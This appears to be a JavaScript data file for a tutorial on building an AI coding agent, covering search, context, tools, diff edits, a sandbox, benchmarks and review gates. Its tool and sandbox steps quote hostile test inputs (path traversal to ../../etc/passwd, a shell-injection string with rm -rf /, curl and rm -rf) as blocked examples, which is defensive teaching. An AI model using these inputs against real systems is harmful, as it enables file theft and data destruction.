      'Run the tests: 3 failed, 1 passed',
      'Note the failing test names',
      'Keep the issue text',
    ] },
    note: { title: 'In practice', text: 'Agents do much better on repositories with fast, reliable tests. Flaky tests make the loop chase noise, so many teams fix flaky tests before turning an agent on.' },
    plain: [
      { term: 'failing test', means: 'A test that shows the bug.', everyday: 'A smoke alarm that is going off.', ai: 'The goal check.' },
      { term: 'reproduce', means: 'Make the bug happen on demand.', everyday: 'Showing the mechanic the noise.', ai: 'Write a test first.' },
      { term: 'flaky test', means: 'Passes or fails at random.', everyday: 'An alarm that goes off by itself.', ai: 'Noise for the loop.' },
    ],
    lines: part(2),
    facts: [
      { label: 'Files', value: '2 modules, 2 test files' },
      { label: 'Tests before', value: '3 failed, 1 passed', hot: true },
      { label: 'discount(200, 10)', value: '20.0, should be 180' },
      { label: 'Version control', value: 'real git' },
    ],
    view: () => row(
      table({ title: 'tests before the fix', cols: ['result'],
        rows: [['FAIL'], ['FAIL'], ['FAIL'], ['pass']],
        lead: (i) => ['discount 10 percent', 'no discount', 'final price PK', 'UK tax'][i], rowTone: (i) => (i < 3 ? 'drop' : 'keep') }),
      col(codeBox(PY_REPO, 'python', 'repo.py'), output(OUT_REPO, { title: 'Output', tone: (i) => (i === 0 ? 'drop' : '') })),
    ),
  },
  {
    label: 'Code search',
    title: 'Find the code: a symbol index, a call graph and text search',
    kind: 'Step',
    body: [
      'The agent cannot read a whole large repository, so it needs ways to find code. A <strong>symbol index</strong> built with Python’s ast module lists every function with its file, line, arguments and the functions it calls.',
      'From that comes a <strong>call graph</strong>: who calls discount()? Two tests and final_price. So a fix must keep final_price and those tests working. Text search with git grep finds 5 lines containing “discount(”.',
      'Bigger tools add more ways in: language servers (go to definition, find references), embeddings over code chunks for “where is the retry logic?”, and repository maps that summarise files. All of them serve the same goal: find the few places that matter.',
    ],
    example: { title: 'Three ways to find code', steps: [
      'Symbols: functions, classes, arguments',
      'Call graph: who calls what',
      'Text search: git grep',
      'Optional: embeddings over code',
    ] },
    note: { title: 'In practice', text: 'Exact search beats semantic search for code more often than people expect, because names are precise. Use embeddings for questions in plain words, and symbols and grep for names.' },
    plain: [
      { term: 'symbol index', means: 'List of functions and classes with locations.', everyday: 'A book’s index.', ai: 'ast.walk.' },
      { term: 'call graph', means: 'Which function calls which.', everyday: 'A family tree of calls.', ai: 'Who uses discount().' },
      { term: 'language server', means: 'Editor service for definitions and references.', everyday: 'A guide who knows every street.', ai: 'LSP.' },
    ],
    lines: part(3),
    facts: [
      { label: 'Functions indexed', value: '7' },
      { label: 'Callers of discount()', value: '3', hot: true },
      { label: 'git grep hits', value: '5 lines' },
      { label: 'Parser', value: 'Python ast' },
    ],
    view: () => row(
      table({ title: 'who calls what', cols: ['calls'],
        rows: [['round'], ['add_tax, discount'], ['round'], ['discount'], ['final_price']],
        lead: (i) => ['discount', 'final_price', 'add_tax', 'two discount tests', 'final price test'][i], rowTone: (i) => (i === 0 ? 'hot' : '') }),
      col(codeBox(PY_SEARCH, 'python', 'code_search.py'), output(OUT_SEARCH, { title: 'Output', tone: (i) => (i === 7 ? 'hot' : '') })),
    ),
  },
  {
    label: 'Context',
    title: 'Build the context: start from the traceback, stay within a budget',
    kind: 'Step',
    body: [
      'What the model sees decides what it can fix. build_context() starts from the <strong>test output</strong>: it takes the failing test names, the functions they call, and the first error lines (“E assert 20.0 == 180, where 20.0 = discount(200, 10)”).',
      'It picks 6 functions and adds the issue text, about <strong>270 tokens</strong>. This toy repository is only 181 tokens in total, so here it is small either way; real repositories have millions of tokens, and choosing what to send is most of the work.',
      'Good context has the error, the code on the path of the failure, the callers that must keep working, and project rules (style, test command). Too little and the model guesses; too much and it gets lost and costs more.',
    ],
    example: { title: 'Context recipe', steps: [
      'Issue text and first error lines',
      'Failing tests',
      'Functions they call, and their callers',
      'Stop at the token budget',
    ] },
    note: { title: 'In practice', text: 'Many tools keep a short rules file in the repository (how to run tests, code style, folders to avoid) and add it to every request. It is cheap and prevents many silly mistakes.' },
    plain: [
      { term: 'context', means: 'Everything sent to the model in one request.', everyday: 'The briefing pack.', ai: 'About 270 tokens.' },
      { term: 'traceback', means: 'The chain of calls at an error.', everyday: 'The trail of footprints.', ai: 'Start point.' },
      { term: 'token budget', means: 'Maximum context size you allow.', everyday: 'A page limit.', ai: '400 here.' },
    ],
    lines: part(4),
    facts: [
      { label: 'Functions picked', value: '6' },
      { label: 'Context', value: 'about 270 tokens', hot: true },
      { label: 'First error', value: 'assert 20.0 == 180' },
      { label: 'Budget', value: '400 tokens' },
    ],
    view: () => row(
      table({ title: 'what goes in', cols: ['why'],
        rows: [['what is wrong'], ['where it fails'], ['code on the failing path'], ['callers to keep working']],
        lead: (i) => ['issue text', 'error lines', 'called functions', 'callers'][i], rowTone: (i) => (i === 1 ? 'hot' : '') }),
      col(codeBox(PY_CONTEXT, 'python', 'context.py'), output(OUT_CONTEXT, { title: 'Output', tone: (i) => (i === 1 ? 'hot' : '') })),
    ),
  },
  {
    label: 'Tools',
    title: 'Give the agent small, typed tools that cannot leave the repository',
    kind: 'Step',
    body: [
      'The agent acts through <strong>tools</strong> (11 Tool Calling): read_file, search, apply_patch and run_tests, each with a schema. The model never gets a raw shell; each tool runs a fixed command and checks its arguments.',
      'safe_path() resolves a path and refuses anything outside the repository, plus .git and .env files. Reading ../../etc/passwd and .git/config were <strong>blocked</strong>; reading shop/tax.py worked.',
      'search() refuses text with shell characters, so an injection hidden in a query (“x”; rm -rf /; echo “”) was blocked before it reached git grep. Issue text and code comments can carry instructions from strangers, so tool arguments are treated as untrusted input (17 Prompt Injection Defense).',
    ],
    example: { title: 'Every tool call', steps: [
      'Check the name is a known tool',
      'Validate arguments against the schema',
      'Check paths stay in the repository',
      'Run a fixed command, return the result',
    ] },
    note: { title: 'In practice', text: 'Give fewer, sharper tools. A tool that runs “any shell command” makes every safety check your problem; a tool that only runs the test command is easy to reason about.' },
    plain: [
      { term: 'tool schema', means: 'Names and types of a tool’s arguments.', everyday: 'A form with fixed boxes.', ai: 'JSON schema.' },
      { term: 'path traversal', means: 'Using ../ to escape a folder.', everyday: 'Sneaking out the back door.', ai: 'Blocked.' },
      { term: 'command injection', means: 'Smuggling shell commands into input.', everyday: 'A note slipped into an order.', ai: 'Refused.' },
    ],
    lines: part(5),
    facts: [
      { label: 'Tools', value: '4' },
      { label: 'Path escape', value: 'blocked', hot: true },
      { label: '.git and .env', value: 'protected' },
      { label: 'Shell injection', value: 'blocked' },
    ],
    view: () => row(
      table({ title: 'tool calls', cols: ['result'],
        rows: [['OK'], ['BLOCKED'], ['BLOCKED'], ['OK'], ['BLOCKED']],
        lead: (i) => ['read shop/tax.py', 'read ../../etc/passwd', 'read .git/config', 'search add_tax(', 'search with injection'][i], rowTone: (i) => ([1, 2, 4].includes(i) ? 'hot' : 'keep') }),
      col(codeBox(PY_TOOLS, 'python', 'tools.py'), output(OUT_TOOLS, { title: 'Output', tone: (i) => ([1, 2, 4].includes(i) ? 'drop' : i === 0 || i === 3 ? 'keep' : '') })),
    ),
  },
  {
    label: 'Diff edits',
    title: 'Edit with unified diffs, and let git check them first',
    kind: 'Step',
    body: [
      'The model proposes edits as a <strong>unified diff</strong>: a few lines of context, minus lines to remove and plus lines to add. Here the fix is one line: price * percent / 100 becomes price * (1 - percent / 100). The diff changes 2 lines out of 8 in the file.',
      'Before anything changes, <strong>git apply --check</strong> tests the patch. A patch with stale context (the model remembered the code wrong) was rejected, as was plain text that was not a diff. A path check rejected a patch aimed at ../etc/hosts.',
      'Diffs are small, cheap in tokens, and easy for a person to review. Rewriting whole files wastes tokens and can quietly change lines the model never meant to touch. Some tools use search-and-replace blocks instead, with the same idea: small, checkable edits.',
    ],
    example: { title: 'Applying an edit', steps: [
      'Model returns a diff',
      'Check every path is inside the repository',
      'git apply --check',
      'Apply only if both pass',
    ] },
    note: { title: 'In practice', text: 'Models often get context lines slightly wrong (whitespace, an old version). Good harnesses re-read the file and ask again, or use fuzzy matching, instead of crashing.' },
    plain: [
      { term: 'unified diff', means: 'Text format for line changes.', everyday: 'Track changes in a document.', ai: '+ and - lines.' },
      { term: 'stale context', means: 'Diff based on old code.', everyday: 'Editing last year’s copy.', ai: 'Rejected.' },
      { term: 'dry run', means: 'Check without changing anything.', everyday: 'Trying the key before turning it.', ai: '--check.' },
    ],
    lines: part(6),
    facts: [
      { label: 'Lines changed', value: '2 of 8' },
      { label: 'Good patch', value: 'applies', hot: true },
      { label: 'Stale context', value: 'rejected' },
      { label: 'Outside repo', value: 'rejected' },
    ],
    view: () => row(
      table({ title: 'git apply --check', cols: ['result'],
        rows: [['APPLIES'], ['REJECTED'], ['REJECTED'], ['REJECTED']],
        lead: (i) => ['good patch', 'stale context', 'path outside repo', 'not a diff'][i], rowTone: (i) => (i === 0 ? 'keep' : 'drop') }),
      col(codeBox(PY_DIFF, 'python', 'patches.py'), output(OUT_DIFF, { title: 'Output', tone: (i) => (i === 6 ? 'drop' : i === 7 || i === 11 ? 'keep' : i >= 12 && i <= 14 ? 'drop' : '') })),
    ),
  },
  {
    label: 'Fix loop',
    title: 'The loop: patch, test, feed failures back, stop at green or the limit',
    kind: 'Step',
    body: [
      'fix_issue() makes a branch, then for each attempt asks the model for a patch, checks and applies it, and runs the <strong>whole test suite</strong>. On failure it sends back the summary and the first error line, and undoes the edit before the next try.',
      'Attempt 1 changed the code to price - percent. It passed 3 of 4 tests but failed with <strong>assert 190 == 180</strong>, so it was rejected. Attempt 2 passed all 4. The change was committed on fix/discount-price: 1 file, 1 insertion, 1 deletion.',
      'The loop stops at green or after 4 attempts; real agents also cap time and cost. Running every test, not just the failing one, catches fixes that break something else. Note that the wrong fix still passed 3 tests: weak tests let wrong fixes through.',
    ],
    example: { title: 'One attempt', steps: [
      'Ask for a patch with the last feedback',
      'Check and apply it',
      'Run all tests',
      'Green: commit. Red: undo and retry',
    ] },
    note: { title: 'In practice', text: 'Watch for an agent that “fixes” a failing test by changing the test. Many harnesses mark test files read-only during a fix, or flag any edit to them for review.' },
    plain: [
      { term: 'feedback', means: 'Test results sent back to the model.', everyday: 'A teacher marking the draft.', ai: 'assert 190 == 180.' },
      { term: 'attempt limit', means: 'Maximum tries before giving up.', everyday: 'Three strikes.', ai: '4.' },
      { term: 'branch', means: 'Separate line of commits.', everyday: 'A draft copy.', ai: 'fix/discount-price.' },
    ],
    lines: part(7),
    facts: [
      { label: 'Attempt 1', value: '1 failed, 3 passed' },
      { label: 'Attempt 2', value: '4 passed', hot: true },
      { label: 'Diff', value: '1 line' },
      { label: 'Branch', value: 'fix/discount-price' },
    ],
    view: () => row(
      table({ title: 'attempts', cols: ['tests', 'decision'],
        rows: [['1 failed, 3 passed', 'undo, retry'], ['4 passed', 'commit']],
        lead: (i) => ['attempt 1', 'attempt 2'][i], rowTone: (i) => (i === 0 ? 'drop' : 'keep') }),
      col(codeBox(PY_LOOP, 'python', 'fix_loop.py'), output(OUT_LOOP, { title: 'Output', tone: (i) => (i === 0 ? 'drop' : i === 1 || i === 2 ? 'keep' : '') })),
    ),
  },
  {
    label: 'Sandbox',
    title: 'The sandbox: limit what the code the agent runs can do',
    kind: 'Step',
    body: [
      'Running tests means running code the agent did not write, and code the agent did write. sandbox_run() starts a separate process with a <strong>clean environment</strong> (no API keys), a 2-second CPU limit, a 512 MB memory limit and a wall-clock timeout.',
      'Results: the secret was not visible; an infinite loop was <strong>killed by the CPU limit</strong>; grabbing 2 GB hit the memory limit; a hanging command was killed after 5 seconds; curl and rm -rf were blocked by rules; a normal test run passed.',
      'A blocklist is only a first layer, since there are endless ways around it. Real agents run inside a container or virtual machine with no network (or an allow-list), a throwaway disk, and no credentials beyond what the task needs (16 Docker).',
    ],
    example: { title: 'Layers of safety', steps: [
      'Clean environment, no secrets',
      'CPU, memory and time limits',
      'Blocked commands',
      'Container or VM, no network',
    ] },
    note: { title: 'In practice', text: 'Treat a repository’s tests and build scripts as untrusted: a malicious package or a test can run anything. That is why hosted coding agents run each task in a fresh, disposable environment.' },
    plain: [
      { term: 'sandbox', means: 'Isolated place to run code.', everyday: 'A test kitchen.', ai: 'Limits and no secrets.' },
      { term: 'resource limit', means: 'Cap on CPU time or memory.', everyday: 'A meter that cuts off.', ai: 'setrlimit.' },
      { term: 'egress', means: 'Network traffic leaving the machine.', everyday: 'Mail going out.', ai: 'Blocked.' },
    ],
    lines: part(8),
    facts: [
      { label: 'Secret visible', value: 'no' },
      { label: 'Infinite loop', value: 'killed at the CPU limit', hot: true },
      { label: 'Memory grab', value: 'stopped' },
      { label: 'curl, rm -rf', value: 'blocked' },
    ],
    view: () => row(
      table({ title: 'sandbox results', cols: ['result'],
        rows: [['no key visible'], ['killed'], ['killed'], ['killed'], ['blocked'], ['blocked'], ['passed']],
        lead: (i) => ['read secrets', 'infinite loop', 'grab 2 GB', 'hang', 'send code out', 'delete repo', 'normal tests'][i], rowTone: (i) => (i === 0 || i === 6 ? 'keep' : 'hot') }),
      col(codeBox(PY_SANDBOX, 'python', 'sandbox.py'), output(OUT_SANDBOX, { title: 'Output', tone: (i) => (i === 0 || i === 6 ? 'keep' : i >= 1 && i <= 5 ? 'hot' : '') })),
    ),
  },
  {
    label: 'Benchmark',
    title: 'Measure it: bug tasks scored by tests the agent never saw',
    kind: 'Step',
    body: [
      'One fixed bug proves little. A <strong>benchmark</strong> is a set of tasks, each with a bug, a visible test the agent can run, and a <strong>hidden test</strong> it never sees. A task counts as solved only if both pass. SWE-bench works this way on real GitHub issues.',
      'On 5 tasks the stand-in solved 4: <strong>pass@1 = 80 percent</strong>. One patch, is_even returning n == 4 or n % 2 == 1, special-cased the visible test. It passed is_even(4) but failed the hidden check on 3.',
      'Scored on visible tests alone, the same run would say 100 percent. Hidden tests, held-out tasks and reading samples by hand keep the number honest. Report pass@1, attempts, time and cost per task, and note how small the set is.',
    ],
    example: { title: 'A fair benchmark', steps: [
      'Real bugs with known fixes',
      'Visible test for the loop',
      'Hidden tests for scoring',
      'Report pass@1, attempts, cost',
    ] },
    note: { title: 'In practice', text: 'Public benchmarks leak into training data over time, so teams keep a private set of tasks from their own repositories and re-run it on every model or prompt change (15 Model Evaluation).' },
    plain: [
      { term: 'pass@1', means: 'Share solved on the first try.', everyday: 'First-time pass rate.', ai: '4 of 5.' },
      { term: 'hidden test', means: 'Check the agent never sees.', everyday: 'The exam paper, not the practice sheet.', ai: 'Catches gaming.' },
      { term: 'overfitting a test', means: 'Code that passes the test, not the task.', everyday: 'Learning the answers, not the subject.', ai: 'n == 4.' },
    ],
    lines: part(9),
    facts: [
      { label: 'Tasks', value: '5' },
      { label: 'pass@1', value: '80 percent', hot: true },
      { label: 'Gamed the test', value: '1' },
      { label: 'Visible-only score', value: '100 percent' },
    ],
    view: () => row(
      table({ title: 'benchmark', cols: ['visible', 'hidden'],
        rows: [['pass', 'pass'], ['pass', 'pass'], ['pass', 'pass'], ['pass', 'pass'], ['pass', 'FAIL']],
        lead: (i) => ['off_by_one', 'wrong_op', 'none_check', 'case', 'overfit_fix'][i], rowTone: (i) => (i === 4 ? 'drop' : '') }),
      col(codeBox(PY_BENCH, 'python', 'benchmark.py'), output(OUT_BENCH, { title: 'Output', tone: (i) => (i === 4 ? 'drop' : i === 5 ? 'hot' : '') })),
    ),
  },
  {
    label: 'Ship and present',
    title: 'Ship it as a pull request a person reviews, and prove it helps',
    kind: 'Step',
    body: [
      'The agent opens a <strong>pull request</strong> from fix/discount-price with a short description: what was wrong, what changed, tests now 4 passed (was 3 failed, 1 passed), 2 attempts, and what it did not check. The description is built from facts, not written freely.',
      'A <strong>review gate</strong> says what the bot may do alone: open a PR. Pushing to main, merging, editing CI or secrets, and changes over 200 lines need a person. In a simulated month: 65 percent of PRs accepted, 39 percent merged without edits, 5.1 percent reverted.',
      'Cost is about 5.2 rupees per task (stand-in prices) against about 25 minutes saved per merged PR. The interview story: the loop, how context is chosen, the tools and sandbox, diffs checked by git, the benchmark with hidden tests, and what you would improve next.',
    ],
    example: { title: 'After launch', steps: [
      'Bot opens PRs, never merges',
      'People review and merge',
      'Track acceptance and reverts',
      'Add failures to the benchmark',
    ] },
    note: { title: 'Interview tip', text: 'Be ready to whiteboard the loop end to end: failing test, code search, context budget, typed tools, diff edits checked by git, the sandbox, the attempt limit, scoring with hidden tests, and the PR review gate, with your numbers and the weaknesses you found.' },
    plain: [
      { term: 'pull request', means: 'Proposed change for review.', everyday: 'A draft handed in for marking.', ai: 'fix/discount-price.' },
      { term: 'acceptance rate', means: 'Share of PRs merged.', everyday: 'How many drafts get approved.', ai: '65 percent.' },
      { term: 'revert rate', means: 'Share of merged PRs undone later.', everyday: 'Returns after a sale.', ai: '5.1 percent.' },
    ],
    lines: part(10),
    facts: [
      { label: 'Bot may', value: 'open PRs only', hot: true },
      { label: 'Accepted', value: '65 percent' },
      { label: 'Reverted', value: '5.1 percent' },
      { label: 'Cost per task', value: 'about 5.2 rupees' },
    ],
    view: () => row(
      col(
        table({ title: 'numbers to watch', cols: ['month'],
          rows: [['65%'], ['39%'], ['5.1%'], ['about 5.2 rupees'], ['80%']],
          lead: (i) => ['accepted', 'merged without edits', 'reverted', 'cost per task', 'benchmark pass@1'][i], rowTone: (i) => (i === 2 ? 'drop' : '') }),
        callout('Start from a failing test, send a small context, act only through checked tools, edit with diffs git can verify, run everything in a sandbox, score with hidden tests, and let a person merge.', 'hot'),
      ),
      col(codeBox(PY_SHIP, 'python', 'pr_bot.py'), output(OUT_SHIP, { title: 'Output', tone: (i) => (i === 3 ? 'keep' : i === 6 ? 'hot' : i === 7 ? 'hot' : '') })),
    ),
  },
  {
    label: 'Interview',
    title: 'Ten questions interviewers ask about AI Coding Assistant',
    kind: 'Interview',
    body: [
      'Cover the answers, say each one out loud in under a minute, then check. Each answer points back to the step or exercise that shows it.',
      'Questions 1, 5, 7 and 8 come up most: the agent loop, safe tools, what stops the loop, and sandboxing. Expect a follow-up asking how you would stop the agent from changing the tests to make them pass.',
    ],
    example: { title: 'A one-minute answer, in four moves', steps: [
      'Say what it is in one plain sentence.',
      'Give an example from a real run.',
      'Say when it matters or when you would use it.',
      'Name the trade-off or the common mistake.',
    ] },
    note: { title: 'Watch out', text: 'For an applied role, present a coding agent you built: the loop, how you chose context, the tools and their checks, diff edits, the sandbox, your benchmark with hidden tests and its numbers, and the review gate, plus the weaknesses you would fix next.' },
    view: () => row(col(...CODE_QA.slice(0, 5)), col(...CODE_QA.slice(5))),
  },
  {
    label: 'Practice',
    title: 'Five exercises, with checked answers',
    kind: 'Practice',
    body: [
      'Do each exercise on paper before you look at the output. The answers were printed by running the solutions (part 11 of the code panel), which import only math.',
      'Exercise 1 is the context budget; 2 is pass@k; 3 is cost per task; 4 is benchmark noise; 5 is whether the bot is worth it.',
    ],
    example: { title: 'How to practise each one', steps: [
      'Predict the output before you run your code.',
      'Write the code without looking at the solution.',
      'Compare with the P1 to P5 lines.',
      'Change one number or row and predict the new result before you rerun.',
    ] },
    note: { title: 'Stretch', text: 'Point this loop at a small open-source repository you know, collect 10 closed bug-fix commits with their tests, revert each fix, connect a real code model, and report pass@1, attempts and cost, with hidden tests taken from the fix commits.' },
    lines: part(11),
    view: () => row(
      col(...CODE_PRACTICE_CARDS),
      col(
        codeBox(CODE_PY_PRACTICE, 'python', 'practice.py'),
        output(CODE_OUT_PRACTICE, { title: 'Answers', tone: () => '' }),
      ),
    ),
  },
  ],
};
